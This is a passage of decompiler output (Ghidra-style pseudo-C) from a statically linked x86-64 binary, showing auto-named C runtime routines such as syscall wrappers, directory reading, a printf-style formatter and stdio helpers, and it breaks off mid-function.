void FUN_00410b83(undefined4 *param_1)

{
  FUN_00410a11(&DAT_0052d320);
  *param_1 = 0;
  FUN_0041082d(&DAT_0052d320);
  FUN_00410224(&DAT_0052d350);
  return;
}



undefined8 FUN_00410bac(long param_1)

{
  undefined8 *puVar1;
  undefined **ppuVar2;
  undefined8 uStack_28;
  
  ppuVar2 = &PTR_LOOP_00528160;
  if ((&uStack_28 < DAT_0052d2d8) &&
     ((&uStack_28 < DAT_0052d2e0 ||
      (ppuVar2 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &uStack_28)))) {
    if (DAT_0053b9d8 == 0) {
      ppuVar2 = (undefined **)(((ulong)&uStack_28 | 0x1fffff) - 0x2ff);
    }
    else {
      ppuVar2 = (undefined **)FUN_0040f2e6();
    }
  }
  puVar1 = (undefined8 *)ppuVar2[0xe];
  while( true ) {
    if ((puVar1 == (undefined8 *)0x0) || (*(undefined8 **)(param_1 + 0x30) <= puVar1))
    goto LAB_00410c2b;
    if (puVar1 <= &uStack_28) break;
    (*(code *)*puVar1)(puVar1[1]);
    puVar1 = (undefined8 *)puVar1[3];
  }
  puVar1 = (undefined8 *)0x0;
LAB_00410c2b:
  ppuVar2[0xe] = (undefined *)puVar1;
  if ((ppuVar2[0x14] != (undefined *)0x0) && (ppuVar2[0x14] < *(undefined **)(param_1 + 0x30))) {
    ppuVar2[0x14] = (undefined *)0x0;
  }
  return uStack_28;
}



// WARNING: Removing unreachable block (ram,0x00410d2f)

undefined4 FUN_00410c72(undefined8 param_1,ulong param_2)

{
  undefined8 *extraout_RDX;
  undefined8 *puVar1;
  undefined8 uStack_180;
  undefined4 uStack_178;
  undefined8 uStack_170;
  undefined1 auStack_168 [136];
  undefined8 uStack_e0;
  long lStack_d8;
  undefined8 uStack_d0;
  undefined1 auStack_c8 [144];
  ulong uStack_38;
  
  FUN_00410bac();
  puVar1 = (undefined8 *)(param_2 & 0xffffffff);
  FUN_004110e4(param_1);
  syscall();
  uStack_38 = param_2 & 0xffffffff;
  if (puVar1 != (undefined8 *)0x0) {
    uStack_e0 = *puVar1;
    FUN_00412e50(auStack_c8,puVar1 + 1,0x80,FUN_00410c99);
    uStack_d0 = 0x410c90;
    lStack_d8 = (long)(int)(*(uint *)(puVar1 + 0x11) | 0x4000000);
  }
  syscall();
  if (extraout_RDX != (undefined8 *)0x0) {
    *extraout_RDX = uStack_180;
    FUN_00412e50(extraout_RDX + 1,auStack_168,0x80);
    *(undefined4 *)(extraout_RDX + 0x11) = uStack_178;
    extraout_RDX[0x12] = uStack_170;
  }
  return 0xd;
}



// WARNING: Removing unreachable block (ram,0x00410d2f)

undefined4 FUN_00410c99(undefined8 param_1,undefined8 *param_2,undefined8 *param_3)

{
  undefined8 local_168;
  undefined4 local_160;
  undefined8 local_158;
  undefined1 local_150 [136];
  undefined8 local_c8;
  long local_c0;
  undefined8 local_b8;
  undefined1 local_b0 [144];
  
  if (param_2 != (undefined8 *)0x0) {
    local_c8 = *param_2;
    FUN_00412e50(local_b0,param_2 + 1,0x80);
    local_b8 = 0x410c90;
    local_c0 = (long)(int)(*(uint *)(param_2 + 0x11) | 0x4000000);
  }
  syscall();
  if (param_3 != (undefined8 *)0x0) {
    *param_3 = local_168;
    FUN_00412e50(param_3 + 1,local_150,0x80);
    *(undefined4 *)(param_3 + 0x11) = local_160;
    param_3[0x12] = local_158;
  }
  return 0xd;
}



// WARNING: Removing unreachable block (ram,0x00410dac)

undefined8 FUN_00410d90(void)

{
  syscall();
  return 9;
}



void FUN_00410dc0(undefined8 *param_1)

{
  undefined8 unaff_RBX;
  undefined8 unaff_RBP;
  undefined8 unaff_R12;
  undefined8 unaff_R13;
  undefined8 unaff_R14;
  undefined8 unaff_R15;
  undefined8 unaff_retaddr;
  
  *param_1 = unaff_RBX;
  param_1[1] = unaff_RBP;
  param_1[2] = unaff_R12;
  param_1[3] = unaff_R13;
  param_1[4] = unaff_R14;
  param_1[5] = unaff_R15;
  param_1[6] = &stack0x00000008;
  param_1[7] = unaff_retaddr;
  FUN_00413974();
  return;
}



// WARNING: Removing unreachable block (ram,0x00410e35)
// WARNING: Removing unreachable block (ram,0x00410e8e)
// WARNING: Removing unreachable block (ram,0x00410e9d)

undefined1  [16]
FUN_00410df0(long param_1,long param_2,undefined8 param_3,undefined8 param_4,undefined8 param_5)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined8 uStack_8;
  
  if ((param_1 != 0) && (param_2 != 0)) {
    *(undefined8 *)(param_2 + -8) = param_4;
    *(long *)(param_2 + -0x10) = param_1;
    syscall();
    auVar3._8_8_ = param_5;
    auVar3._0_8_ = 0x38;
    return auVar3;
  }
  uVar2 = 0x16;
  puVar1 = (undefined4 *)FUN_0040c803(param_1,param_2,param_3,0x16,param_5);
  *puVar1 = uVar2;
  auVar4._8_8_ = uStack_8;
  auVar4._0_8_ = 0xffffffff;
  return auVar4;
}



// WARNING: Removing unreachable block (ram,0x00410e8e)

undefined8 FUN_00410e44(void)

{
  syscall();
  return 0x48;
}



// WARNING: Removing unreachable block (ram,0x00410ec5)

void FUN_00410ea8(void)

{
  do {
    syscall();
  } while( true );
}



// WARNING: Removing unreachable block (ram,0x00410ee7)

undefined8 FUN_00410ed4(void)

{
  syscall();
  return 0x50;
}



// WARNING: Removing unreachable block (ram,0x00410f12)

undefined8 FUN_00410efc(void)

{
  syscall();
  return 0xe4;
}



// WARNING: Removing unreachable block (ram,0x00410f3e)

undefined8 FUN_00410f28(void)

{
  syscall();
  return 3;
}



// WARNING: Removing unreachable block (ram,0x00410f6d)

undefined8 FUN_00410f54(void)

{
  syscall();
  return 0x21;
}



// WARNING: Removing unreachable block (ram,0x00410f93)

undefined8 FUN_00410f80(void)

{
  syscall();
  return 0x39;
}



// WARNING: Removing unreachable block (ram,0x00410fe7)

undefined8 FUN_00410fd4(void)

{
  syscall();
  return 0x6b;
}



ulong FUN_00410ffc(void)

{
  ulong uVar1;
  
  uVar1 = 0x1000;
  if (DAT_0052f3c8 != 0) {
    uVar1 = DAT_0052f3c8 & 0xffffffff;
  }
  return uVar1;
}



// WARNING: Removing unreachable block (ram,0x00411023)

undefined8 FUN_00411010(void)

{
  syscall();
  return 0x27;
}



// WARNING: Removing unreachable block (ram,0x0041104b)

undefined8 FUN_00411038(void)

{
  syscall();
  return 0x6e;
}



// WARNING: Removing unreachable block (ram,0x00411075)

undefined8 FUN_00411060(void)

{
  syscall();
  return 0x61;
}



// WARNING: Removing unreachable block (ram,0x0041109b)

undefined8 FUN_00411088(void)

{
  syscall();
  return 0x60;
}



// WARNING: Removing unreachable block (ram,0x004110c9)

undefined8 FUN_004110b0(void)

{
  syscall();
  return 0x3e;
}



// WARNING: Removing unreachable block (ram,0x00411135)

undefined8 thunk_FUN_0041111c(void)

{
  syscall();
  return 8;
}



// WARNING: Removing unreachable block (ram,0x00411135)

undefined8 FUN_004110e4(long param_1,int param_2)

{
  if (*(int *)(param_1 + 0x40) != 0) {
    FUN_0041169c(2,param_1 + 0x48,0);
  }
  if (param_2 == 0) {
    param_2 = 1;
  }
  FUN_00415a3c(param_1,param_2);
  syscall();
  return 8;
}



// WARNING: Removing unreachable block (ram,0x00411135)

undefined8 FUN_0041111c(void)

{
  syscall();
  return 8;
}



// WARNING: Removing unreachable block (ram,0x0041118b)

undefined8 FUN_00411178(void)

{
  syscall();
  return 0xb;
}



// WARNING: Removing unreachable block (ram,0x004111b3)

undefined8 FUN_004111a0(void)

{
  syscall();
  return 0x23;
}



// WARNING: Removing unreachable block (ram,0x00411218)

undefined8 FUN_004111c8(void)

{
  syscall();
  return 2;
}



// WARNING: Removing unreachable block (ram,0x004112c3)

undefined8 FUN_004112b0(void)

{
  syscall();
  return 0x16;
}



// WARNING: Removing unreachable block (ram,0x004112ee)

undefined8 FUN_004112d8(void)

{
  syscall();
  return 7;
}



// WARNING: Removing unreachable block (ram,0x0041131d)

undefined8 FUN_00411304(void)

{
  syscall();
  return 0x9d;
}



undefined1  [16]
FUN_00411330(ulong param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,int param_5)

{
  undefined4 uVar1;
  long lVar2;
  long lVar3;
  undefined4 *puVar4;
  undefined1 auVar5 [16];
  undefined8 uStack_38;
  
  lVar2 = thunk_FUN_0041111c(param_1,0,1);
  if (lVar2 != -1) {
    lVar3 = thunk_FUN_0041111c(param_1 & 0xffffffff,param_4,0);
    if (lVar3 != -1) {
      if (param_5 == 1) {
        lVar3 = FUN_00411790(param_1 & 0xffffffff,param_2,param_3);
      }
      else {
        lVar3 = FUN_004114a0(param_1 & 0xffffffff,param_2,param_3);
      }
      puVar4 = (undefined4 *)FUN_0040c803();
      uVar1 = *puVar4;
      lVar2 = thunk_FUN_0041111c(param_1 & 0xffffffff,lVar2,0);
      if ((lVar2 != -1) || (lVar3 == -1)) {
        *puVar4 = uVar1;
        goto LAB_004113c6;
      }
    }
  }
  lVar3 = -1;
LAB_004113c6:
  auVar5._8_8_ = uStack_38;
  auVar5._0_8_ = lVar3;
  return auVar5;
}



// WARNING: Removing unreachable block (ram,0x004114b3)

undefined8 FUN_004114a0(void)

{
  syscall();
  return 0;
}



// WARNING: Removing unreachable block (ram,0x004114db)

undefined8 FUN_004114c8(void)

{
  syscall();
  return 0x59;
}



// WARNING: Removing unreachable block (ram,0x00411506)

undefined8 FUN_004114f0(void)

{
  syscall();
  return 0x92;
}



// WARNING: Removing unreachable block (ram,0x00411532)

undefined8 FUN_0041151c(void)

{
  syscall();
  return 0x93;
}



// WARNING: Removing unreachable block (ram,0x0041155e)

undefined8 FUN_00411548(void)

{
  syscall();
  return 0x8f;
}



// WARNING: Removing unreachable block (ram,0x0041158a)

undefined8 FUN_00411574(void)

{
  syscall();
  return 0x91;
}



// WARNING: Removing unreachable block (ram,0x004115b9)

undefined8 FUN_004115a0(void)

{
  syscall();
  return 0x90;
}



// WARNING: Removing unreachable block (ram,0x004115df)

undefined8 FUN_004115cc(void)

{
  syscall();
  return 0x18;
}



// WARNING: Removing unreachable block (ram,0x0041160d)

undefined8 FUN_004115f4(void)

{
  syscall();
  return 0x17;
}



// WARNING: Removing unreachable block (ram,0x00411639)

undefined8 FUN_00411620(void)

{
  syscall();
  return 0x6d;
}



// WARNING: Removing unreachable block (ram,0x00411661)

undefined8 FUN_0041164c(void)

{
  syscall();
  return 0xa0;
}



// WARNING: Removing unreachable block (ram,0x00411687)

undefined8 FUN_00411674(void)

{
  syscall();
  return 0x70;
}



// WARNING: Removing unreachable block (ram,0x004116de)

undefined8 FUN_0041169c(uint param_1,long param_2)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  if (param_1 < 3 || param_2 == 0) {
    syscall();
    uVar2 = 0xe;
  }
  else {
    puVar1 = (undefined4 *)FUN_0040c803();
    *puVar1 = 0x16;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}



// WARNING: Removing unreachable block (ram,0x0041170c)

undefined8 FUN_004116f4(void)

{
  syscall();
  return 0x82;
}



// WARNING: Removing unreachable block (ram,0x00411733)

undefined8 FUN_00411720(void)

{
  syscall();
  return 0xc9;
}



void FUN_00411748(undefined8 param_1)

{
  FUN_00411758(0xffffffff,param_1,0,0);
  return;
}



// WARNING: Removing unreachable block (ram,0x00411774)

undefined8 FUN_00411758(void)

{
  syscall();
  return 0x3d;
}



void FUN_00411788(void)

{
  FUN_00411758();
  return;
}



// WARNING: Removing unreachable block (ram,0x004117a6)

undefined8 FUN_00411790(void)

{
  syscall();
  return 1;
}



undefined8 FUN_004117bc(int *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  undefined8 uVar3;
  undefined1 auStack_38 [32];
  
  if (*param_1 == -1) {
    puVar2 = (undefined4 *)FUN_0040c803();
    *puVar2 = 9;
    uVar3 = 0xffffffff;
  }
  else {
    FUN_0040fede(auStack_38,FUN_0041082d,param_1 + 0xc);
    FUN_00410a11(param_1 + 0xc);
    iVar1 = *param_1;
    *param_1 = -1;
    FUN_0040ff83(auStack_38,1);
    FUN_00414693(*(undefined8 *)(param_1 + 6));
    FUN_00414693(param_1);
    uVar3 = FUN_00410f28(iVar1);
  }
  return uVar3;
}



int * FUN_00411830(undefined8 param_1)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  undefined4 *puVar4;
  int *piVar5;
  long lVar6;
  undefined1 auStack_a8 [56];
  ulong local_70;
  
  iVar2 = FUN_004111c8(param_1,0x10800);
  if (iVar2 < 0) {
    return (int *)0x0;
  }
  iVar3 = FUN_00415ad8(iVar2,auStack_a8);
  if ((iVar3 < 0) || (iVar3 = FUN_00410e44(iVar2,2,1), iVar3 < 0)) {
    puVar4 = (undefined4 *)FUN_0040c803();
    uVar1 = *puVar4;
    FUN_00410f28(iVar2);
    *puVar4 = uVar1;
  }
  else {
    piVar5 = (int *)FUN_00413b00(0x58);
    if (piVar5 != (int *)0x0) {
      *piVar5 = iVar2;
      piVar5[8] = 0;
      piVar5[9] = 0;
      piVar5[4] = 0;
      piVar5[5] = 0;
      piVar5[2] = 0;
      piVar5[3] = 0;
      *(ulong *)(piVar5 + 10) = local_70;
      if (local_70 < 0x200) {
        piVar5[10] = 0x200;
        piVar5[0xb] = 0;
      }
      lVar6 = FUN_00414368(1,*(undefined8 *)(piVar5 + 10));
      *(long *)(piVar5 + 6) = lVar6;
      if (lVar6 != 0) {
        FUN_0041070e(piVar5 + 0xc,0);
        return piVar5;
      }
      FUN_00414693(piVar5);
    }
    FUN_00410f28(iVar2);
    puVar4 = (undefined4 *)FUN_0040c803();
    *puVar4 = 0xc;
  }
  return (int *)0x0;
}



long * FUN_00411924(undefined4 *param_1)

{
  long lVar1;
  long *plVar2;
  undefined1 auStack_38 [40];
  
  FUN_0040fede(auStack_38,FUN_0041082d,param_1 + 0xc);
  FUN_00410a11(param_1 + 0xc);
  do {
    if (*(ulong *)(param_1 + 4) <= *(ulong *)(param_1 + 2)) {
      lVar1 = FUN_00415b2c(*param_1,*(undefined8 *)(param_1 + 6),*(undefined8 *)(param_1 + 10));
      if (lVar1 < 1) {
        plVar2 = (long *)0x0;
        break;
      }
      *(long *)(param_1 + 4) = lVar1;
      *(undefined8 *)(param_1 + 2) = 0;
    }
    plVar2 = (long *)(*(long *)(param_1 + 2) + *(long *)(param_1 + 6));
    *(ulong *)(param_1 + 2) = *(long *)(param_1 + 2) + (ulong)*(ushort *)(plVar2 + 2);
    *(long *)(param_1 + 8) = plVar2[1];
  } while (*plVar2 == 0);
  FUN_0040ff83(auStack_38,1);
  return plVar2;
}



ulong FUN_004119b4(void)

{
  long local_28;
  long local_20;
  
  FUN_00415dd0(&local_28);
  return (local_20 + local_28) * 10000 & 0x7fffffffffffffff;
}



void FUN_004119e4(char *param_1)

{
  undefined *puVar1;
  
  if ((param_1 == (char *)0x0) || (puVar1 = &DAT_0041f968, *param_1 == '\0')) {
    param_1 = "";
    puVar1 = &DAT_0041f96a;
  }
  FUN_00411aec(PTR_DAT_00528930,"%s%s%m\n",param_1,puVar1);
  return;
}



void FUN_00411a14(undefined8 param_1)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  
  piVar3 = (int *)FUN_0040c803();
  iVar1 = *piVar3;
  iVar2 = FUN_00415d5c(param_1);
  if ((iVar2 < 0) && (*piVar3 == 0x14)) {
    *piVar3 = iVar1;
    FUN_00415df8(param_1);
    return;
  }
  return;
}



void FUN_00411a4c(undefined8 param_1)

{
  byte in_AL;
  
                    // WARNING: Could not recover jumptable at 0x00411a8a. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(&LAB_00411aac + (ulong)in_AL * -4))(param_1,param_1,&LAB_00411aac + (ulong)in_AL * -4);
  return;
}



void FUN_00411aec(undefined8 param_1,undefined8 param_2)

{
  byte in_AL;
  
                    // WARNING: Could not recover jumptable at 0x00411b22. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(&LAB_00411b44 + (ulong)in_AL * -4))(param_1,param_2,&LAB_00411b44 + (ulong)in_AL * -4);
  return;
}



void FUN_00411b7c(void)

{
  byte in_AL;
  
                    // WARNING: Could not recover jumptable at 0x00411bad. Too many branches
                    // WARNING: Treating indirect jump as call
  (*(code *)(&LAB_00411bcf + (ulong)in_AL * -4))();
  return;
}



undefined4 FUN_00411c08(undefined1 *param_1,ulong param_2,undefined8 param_3,undefined8 param_4)

{
  undefined4 uVar1;
  ulong uVar2;
  undefined2 local_b8;
  undefined1 local_b6;
  undefined4 local_b4;
  undefined1 *local_b0;
  undefined1 *local_a8;
  undefined1 *local_a0;
  undefined1 *local_98;
  undefined1 *local_90;
  undefined1 *local_88;
  undefined8 local_80;
  undefined4 local_70;
  undefined4 local_68;
  undefined1 local_60 [48];
  
  local_b4 = 0xfffffffe;
  local_b8 = 0xd0;
  local_b6 = 0;
  local_70 = 0;
  local_68 = 1;
  FUN_00411d3b(local_60);
  uVar2 = ~(ulong)param_1;
  if (param_2 < ~(ulong)param_1) {
    uVar2 = param_2;
  }
  local_80 = 0;
  local_a8 = param_1 + uVar2;
  local_b0 = param_1;
  local_a0 = param_1;
  local_98 = param_1;
  local_90 = param_1;
  local_88 = local_a8;
  uVar1 = FUN_00411f48(&local_b8,param_3,param_4);
  if (uVar2 != 0) {
    if (local_a0 == local_a8) {
      local_a0 = local_a8 + -1;
    }
    *local_a0 = 0;
  }
  return uVar1;
}



undefined8 FUN_00411cd0(void)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  short sVar4;
  undefined4 *puVar5;
  undefined8 uStack_28;
  
  puVar5 = (undefined4 *)FUN_0040c803();
  uVar2 = DAT_005289e0;
  uVar1 = *puVar5;
  sVar4 = FUN_004135dc(0);
  uVar3 = DAT_00528a60;
  DAT_005289e0 = CONCAT22(DAT_005289e0._2_2_,(ushort)uVar2 ^ (1 - sVar4) * 0x100);
  sVar4 = FUN_004135dc(1);
  DAT_00528a60 = CONCAT22(DAT_00528a60._2_2_,(ushort)uVar3 ^ (1 - sVar4) * 0x100);
  *puVar5 = uVar1;
  return uStack_28;
}



void FUN_00411d3b(undefined8 param_1)

{
  FUN_00412e50(param_1,&DAT_0041dd40,0x28);
  return;
}



void FUN_00411d4a(void)

{
  undefined8 uVar1;
  int iVar2;
  undefined2 *puVar3;
  byte *pbVar4;
  
  FUN_00411d3b(&DAT_00528960);
  FUN_00411d3b(&DAT_005289a0);
  for (puVar3 = (undefined2 *)PTR_DAT_00528948; pbVar4 = PTR_DAT_00528948,
      puVar3 != (undefined2 *)0x0; puVar3 = *(undefined2 **)(puVar3 + 0x1c)) {
    iVar2 = FUN_004108b6(puVar3 + 0x2c);
    if (iVar2 != 0) {
      uVar1 = *(undefined8 *)(puVar3 + 4);
      *puVar3 = 0x30;
      *(undefined8 *)(puVar3 + 0x14) = uVar1;
      *(undefined8 *)(puVar3 + 0x18) = uVar1;
      *(undefined8 *)(puVar3 + 0xc) = uVar1;
      *(undefined8 *)(puVar3 + 0x10) = uVar1;
    }
    *(undefined4 *)(puVar3 + 0x28) = 1;
    FUN_00411d3b(puVar3 + 0x2c);
  }
  for (; pbVar4 != (byte *)0x0; pbVar4 = *(byte **)(pbVar4 + 0x38)) {
    if ((*pbVar4 & 0x40) != 0) {
      FUN_00411dd4(pbVar4);
    }
  }
  return;
}



long FUN_00411dd4(long param_1)

{
  if (*(long *)(param_1 + 0x18) != *(long *)(param_1 + 8)) {
    *(long *)(param_1 + 0x18) = *(long *)(param_1 + 8);
    FUN_00416058();
  }
  return *(long *)(param_1 + 0x18) - *(long *)(param_1 + 8);
}



undefined4 FUN_00411dfc(ushort *param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined1 auStack_48 [32];
  
  iVar1 = *(int *)(param_1 + 0x28);
  if (iVar1 == 0) {
    FUN_0040fede(auStack_48,FUN_0041082d,param_1 + 0x2c);
    FUN_00410a11(param_1 + 0x2c);
  }
  if ((*param_1 & 0xc0) != 0xc0) {
    uVar3 = 0xffffffff;
    iVar2 = FUN_004161f0(param_1,0x80);
    if (iVar2 != 0) goto LAB_00411e6a;
  }
  uVar3 = FUN_00411f48(param_1,param_2,param_3);
LAB_00411e6a:
  if (iVar1 == 0) {
    FUN_0040ff83(auStack_48,1);
  }
  return uVar3;
}



undefined1  [16] FUN_00411e8c(undefined8 param_1,undefined1 param_2,long param_3)

{
  long lVar1;
  long lVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_28;
  undefined1 local_19;
  
  local_19 = param_2;
  for (lVar2 = param_3; lVar2 != 0; lVar2 = lVar2 + -1) {
    lVar1 = FUN_004160ec(&local_19,1,param_1);
    if (lVar1 != 1) break;
  }
  auVar3._8_8_ = uStack_28;
  auVar3._0_8_ = param_3 - lVar2;
  return auVar3;
}



// WARNING: Type propagation algorithm not settling

int FUN_00411f48(undefined8 param_1,char *param_2,undefined8 param_3)

{
  int iVar1;
  long lVar2;
  undefined8 uVar3;
  char *pcVar4;
  undefined4 *puVar5;
  undefined1 *puVar6;
  long lVar7;
  int iVar8;
  long *plVar9;
  byte bVar10;
  undefined1 *puVar11;
  uint uVar12;
  char cVar13;
  uint uVar14;
  int local_1dc;
  char *local_1d8;
  int local_1d0;
  int local_1cc;
  uint local_1c4;
  char local_1c0;
  int local_1bc;
  int local_1b8;
  uint local_1b4;
  undefined4 uStack_1b0;
  long alStack_178 [20];
  char local_d8 [127];
  undefined1 local_59;
  undefined4 local_58 [2];
  long local_50;
  long *local_48 [3];
  
  iVar1 = FUN_00412584(&local_1d8);
  if (iVar1 < 0) {
    lVar2 = FUN_00413250(local_1d8);
    if (lVar2 == 0) {
      return -1;
    }
    FUN_004160ec(local_1d8,lVar2,param_1);
  }
  else {
    FUN_004125f8(&local_1d8,param_3);
    local_1dc = 0;
    pcVar4 = param_2;
LAB_00411fc3:
    do {
      while( true ) {
        while( true ) {
          for (; *param_2 != '%' && *param_2 != '\0'; param_2 = param_2 + 1) {
          }
          if (param_2 != pcVar4) {
            iVar1 = 0;
            lVar2 = (long)param_2 - (long)pcVar4;
            if (0 < lVar2) {
              iVar1 = FUN_004160ec(pcVar4,lVar2,param_1);
            }
            if (iVar1 != lVar2) {
              return -1;
            }
            local_1dc = local_1dc + iVar1;
          }
          if (*param_2 == '\0') {
            return local_1dc;
          }
          pcVar4 = param_2 + 1;
          if (param_2[1] != '%') break;
          param_2 = param_2 + 2;
        }
        local_50 = 0;
        local_1d8 = pcVar4;
        FUN_00412836(&local_1d8);
        FUN_0041263c(&local_1d8);
        plVar9 = alStack_178 + 2;
        if (0 < local_1bc) {
          plVar9 = alStack_178 + (ulong)uStack_1b0._2_1_ * 2;
        }
        for (iVar1 = 0; iVar1 < local_1b8; iVar1 = iVar1 + 1) {
          local_48[iVar1] = plVar9;
          plVar9 = plVar9 + 2;
        }
        if (local_1b4 != 0) break;
        FUN_004162dc(*local_48[0],local_1c4 & 0xf00,(long)local_1dc);
        param_2 = local_1d8;
        pcVar4 = local_1d8;
      }
      if (local_1b4 < 8) {
        iVar1 = (int)(char)(&DAT_0041dd81)[(int)(local_1b4 - 1)];
        bVar10 = 0x57;
        if (iVar1 == 10) {
          bVar10 = (-((local_1c4 & 0x20) == 0) & 0x2bU) + 0x2c;
          if ((local_1c4 & 0x40) != 0) {
            bVar10 = bVar10 | 0x80;
          }
        }
        if (local_1b4 < 6) {
          if (local_1b4 == 3) {
            bVar10 = 0x37;
            goto LAB_00412109;
          }
          uVar14 = 6;
          if (local_1b4 != 1) goto LAB_00412109;
        }
        else {
          iVar1 = -iVar1;
LAB_00412109:
          uVar14 = 0xb;
        }
        uVar12 = 0x400;
        cVar13 = ' ';
        if (local_1d0 < 0) {
          cVar13 = local_1c0;
        }
        if (local_1b4 != 1) {
          uVar12 = (&uStack_1b0)[uStack_1b0._2_1_] & 0xf00;
        }
        uVar3 = FUN_00416284(uVar12,local_48[0],iVar1);
        pcVar4 = (char *)FUN_0041630c(&local_59,uVar3,iVar1,bVar10);
        if (5 < local_1b4) {
          if (*pcVar4 == '-') {
            local_1c4 = local_1c4 | 2;
            pcVar4 = pcVar4 + 1;
            uVar14 = 2;
          }
          else if ((local_1c4 & 2) == 0) {
            if ((local_1c4 & 1) != 0) {
              uVar14 = 4;
            }
          }
          else {
            uVar14 = 0;
          }
        }
        puVar11 = &local_59 + -(long)pcVar4;
        iVar8 = local_1d0;
        if (local_1d0 < 0) {
          iVar8 = 1;
        }
        if ((local_1c4 & 0x10) != 0) {
          if (local_1b4 < 3) {
            uVar14 = 6;
          }
          if (local_1b4 == 3) {
            uVar14 = 9;
          }
          else if ((local_1b4 == 4) && ((undefined1 *)(long)iVar8 <= puVar11)) {
            iVar8 = 1;
            if (*pcVar4 != '0') {
              iVar8 = (int)puVar11 + 1;
            }
          }
        }
        if (*pcVar4 == '0') {
          if (5 < uVar14) {
            uVar14 = 0xb;
          }
          if (local_1b4 == 1) {
            puVar11 = (undefined1 *)0x5;
            iVar8 = 0;
            pcVar4 = "(nil)";
          }
          else if (iVar8 == 0) {
            puVar11 = (undefined1 *)0x0;
          }
        }
        iVar1 = 0;
        if (puVar11 < (undefined1 *)(long)iVar8) {
          iVar1 = iVar8 - (int)puVar11;
        }
      }
      else {
        if (local_1b4 < 0x10) {
          lVar2 = FUN_004163c8(param_1,&local_1d0,&LAB_00411ed0);
          if (lVar2 < 0) {
            return -1;
          }
          local_1dc = local_1dc + (int)lVar2;
          param_2 = local_1d8;
          pcVar4 = local_1d8;
          goto LAB_00411fc3;
        }
        if (local_1b4 < 0x12) {
          local_58[0] = 0;
          if (local_1b4 == 0x11) {
            local_50 = *local_48[0];
            if (local_50 == 0) {
LAB_004123ed:
              puVar11 = (undefined1 *)0x6;
              iVar1 = 0;
              uVar14 = 0xb;
              cVar13 = ' ';
              pcVar4 = "(null)";
            }
            else {
              lVar2 = -1;
              if (-1 < local_1d0) {
                lVar2 = (long)local_1d0;
              }
              puVar11 = (undefined1 *)FUN_00415fbc(&local_50,&local_50,lVar2,local_58);
              if (puVar11 == (undefined1 *)0xffffffffffffffff) {
                return -1;
              }
              iVar1 = 0;
              uVar14 = 0xb;
              cVar13 = ' ';
              pcVar4 = (char *)0x0;
            }
          }
          else {
            pcVar4 = local_d8;
            puVar11 = (undefined1 *)FUN_00415f78(pcVar4,(int)*local_48[0],local_58);
            if (puVar11 == (undefined1 *)0xffffffffffffffff) {
              return -1;
            }
            iVar1 = 0;
            uVar14 = 0xb;
            cVar13 = ' ';
            local_d8[(long)puVar11] = '\0';
          }
        }
        else {
          if (local_1b4 < 0x14) {
            if (local_1b4 != 0x13) {
              pcVar4 = local_d8;
              puVar11 = (undefined1 *)0x1;
              iVar1 = 0;
              uVar14 = 0xb;
              cVar13 = ' ';
              local_d8[1] = 0;
              local_d8[0] = (char)(int)*local_48[0];
              goto LAB_00412407;
            }
            pcVar4 = (char *)*local_48[0];
            if (pcVar4 == (char *)0x0) goto LAB_004123ed;
          }
          else {
            if (local_1b4 != 0x14) {
              return -1;
            }
            puVar5 = (undefined4 *)FUN_0040c803();
            pcVar4 = (char *)FUN_00413488(*puVar5,local_d8,0x80);
          }
          uVar14 = 0xb;
          lVar2 = -1;
          if (-1 < local_1d0) {
            lVar2 = (long)local_1d0;
          }
          iVar1 = 0;
          puVar11 = (undefined1 *)FUN_004133b8(pcVar4,lVar2);
          cVar13 = ' ';
        }
      }
LAB_00412407:
      puVar6 = puVar11 + iVar1;
      if (uVar14 != 0xb) {
        puVar6 = puVar6 + (ulong)(5 < uVar14) + 1;
      }
      iVar8 = 0;
      if (puVar6 < (undefined1 *)(long)local_1cc) {
        iVar8 = local_1cc - (int)puVar6;
      }
      local_1dc = local_1dc + iVar8 + (int)puVar6;
      if (cVar13 == '0') {
        iVar1 = iVar1 + iVar8;
        iVar8 = 0;
      }
      if ((local_1c4 & 8) == 0) {
        lVar2 = FUN_00411e8c(param_1,0x20,(long)iVar8);
        if (lVar2 != iVar8) {
          return -1;
        }
        iVar8 = 0;
      }
      FUN_00412d90(&DAT_0041dd75 + (int)uVar14,param_1);
      lVar2 = FUN_00411e8c(param_1,0x30,(long)iVar1);
      if (lVar2 != iVar1) {
        return -1;
      }
      if (local_50 == 0) {
        puVar6 = (undefined1 *)0x0;
        if (puVar11 != (undefined1 *)0x0) {
          puVar6 = (undefined1 *)FUN_004160ec(pcVar4,puVar11,param_1);
        }
        if (puVar6 != puVar11) {
          return -1;
        }
      }
      else {
        local_58[0] = 0;
        for (; puVar11 != (undefined1 *)0x0; puVar11 = puVar11 + -lVar7) {
          puVar6 = (undefined1 *)0x80;
          if (puVar11 < (undefined1 *)0x81) {
            puVar6 = puVar11;
          }
          lVar2 = FUN_00415fbc(local_d8,&local_50,puVar6,local_58);
          lVar7 = 0;
          if (lVar2 != 0) {
            lVar7 = FUN_004160ec(local_d8,lVar2,param_1);
          }
          if (lVar7 != lVar2) {
            return -1;
          }
        }
      }
      lVar2 = FUN_00411e8c(param_1,0x20,(long)iVar8);
      param_2 = local_1d8;
      pcVar4 = local_1d8;
    } while (lVar2 == iVar8);
  }
  return -1;
}



undefined1  [16] FUN_00412584(undefined8 *param_1,char *param_2)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  char *pcVar3;
  int iVar4;
  undefined1 auVar5 [16];
  undefined8 uStack_18;
  
  FUN_00412ec0(param_1,0,0x100);
  *(int *)((long)param_1 + 0x1c) = *(int *)((long)param_1 + 0x1c) + -1;
  puVar1 = (undefined4 *)((long)param_1 + 0x2c);
  *param_1 = param_2;
  iVar4 = 9;
  do {
    *puVar1 = 8;
    puVar1 = puVar1 + 1;
    iVar4 = iVar4 + -1;
    pcVar3 = param_2;
